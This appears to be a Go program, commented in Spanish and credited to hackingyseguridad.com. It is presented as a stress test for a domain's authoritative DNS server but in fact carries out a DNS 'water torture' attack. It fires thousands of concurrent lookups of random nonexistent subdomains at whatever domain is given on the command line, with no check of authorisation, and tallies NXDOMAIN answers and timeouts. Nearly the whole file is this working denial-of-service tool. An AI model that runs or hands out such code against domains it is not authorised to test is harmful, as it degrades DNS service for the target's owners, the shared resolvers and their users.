// prueba de estress al autoritativo de dominio 
// go run watertorture.com dominio.com
// Monitor en otra consola en paralelo: 
// sudo tcpdump -i any -nn -l 'udp port 53' | grep --line-buffered 'hackingyseguridad.com'
// (R)  hackingyseguridad.com  2026

package main

import (
	"context"
	"fmt"
	"math/rand"
	"net"
	"os"
	"sync"
	"sync/atomic"
	"time"
)

const (
	// Número de consultas concurrentes
	concurrency = 5000

	// Número total de consultas
	totalQueries = 10000

	// Tiempo de espera por consulta
	queryTimeout = 2 * time.Second
)

// Generar una cadena aleatoria de subdominio (letras minúsculas + números)
func randomSubdomain(length int) string {
	const charset = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, length)
	for i := range b {
		b[i] = charset[rand.Intn(len(charset))]
	}
	return string(b)
}

func main() {
	// Verificar que se haya pasado el dominio como argumento
	if len(os.Args) < 2 {
		fmt.Fprintf(os.Stderr, "Uso: go run watertorture.go <dominio>\n")
		fmt.Fprintf(os.Stderr, "Ejemplo: go run watertorture.go hackingyseguridad.com\n")
		os.Exit(1)
	}

	baseDomain := os.Args[1]

	// Validar que el dominio no esté vacío
	if baseDomain == "" {
		fmt.Fprintln(os.Stderr, "Error: el dominio no puede estar vacío")
		os.Exit(1)
	}

	fmt.Printf("Dominio objetivo: %s\n", baseDomain)
	fmt.Printf("Concurrencia: %d\n", concurrency)
	fmt.Printf("Total de consultas: %d\n", totalQueries)
	fmt.Println("Iniciando prueba...")
	fmt.Println()

	// Inicializar semilla aleatoria
	rand.Seed(time.Now().UnixNano())

	// Contador de consultas completadas
	var completed int64

	// Contador de errores NXDOMAIN (esperados)
	var nxdomain int64

	// Contador de otros errores
	var otherErrors int64

	// Canal de espera
	var wg sync.WaitGroup
	wg.Add(concurrency)

	// Registrar tiempo de inicio
	start := time.Now()

	// Iniciar workers concurrentes
	for i := 0; i < concurrency; i++ {
		go func(workerID int) {
			defer wg.Done()

			// Cada worker procesa un número fijo de consultas
			perWorker := totalQueries / concurrency
			for j := 0; j < perWorker; j++ {
				// Generar subdominio aleatorio (longitud 8-16)
				sub := randomSubdomain(8 + rand.Intn(9))
				fqdn := fmt.Sprintf("%s.%s", sub, baseDomain)

				// Crear contexto con tiempo de espera
				ctx, cancel := context.WithTimeout(context.Background(), queryTimeout)

				// Realizar consulta DNS
				_, err := net.DefaultResolver.LookupHost(ctx, fqdn)
				cancel()

				// Clasificar el resultado
				if err != nil {
					if dnsErr, ok := err.(*net.DNSError); ok {
						if dnsErr.IsNotFound {
							// NXDOMAIN esperado (nombre inexistente)
							atomic.AddInt64(&nxdomain, 1)
						} else {
							// Otro tipo de error (timeout, servidor no responde, etc.)
							atomic.AddInt64(&otherErrors, 1)
						}
					} else {
						atomic.AddInt64(&otherErrors, 1)
					}
				}

				// Actualizar contador
				atomic.AddInt64(&completed, 1)
			}
		}(i)
	}

	// Esperar a que todos los workers terminen
	wg.Wait()

	// Calcular duración total y QPS
	elapsed := time.Since(start)
	qps := float64(totalQueries) / elapsed.Seconds()

	// Mostrar resultados
	fmt.Println("=== Resultados ===")
	fmt.Printf("Consultas completadas: %d\n", atomic.LoadInt64(&completed))
	fmt.Printf("NXDOMAIN (esperados): %d\n", atomic.LoadInt64(&nxdomain))
	fmt.Printf("Otros errores (timeout/fallo): %d\n", atomic.LoadInt64(&otherErrors))
	fmt.Printf("Tiempo total: %v\n", elapsed)
	fmt.Printf("QPS aproximado: %.2f\n", qps)
}
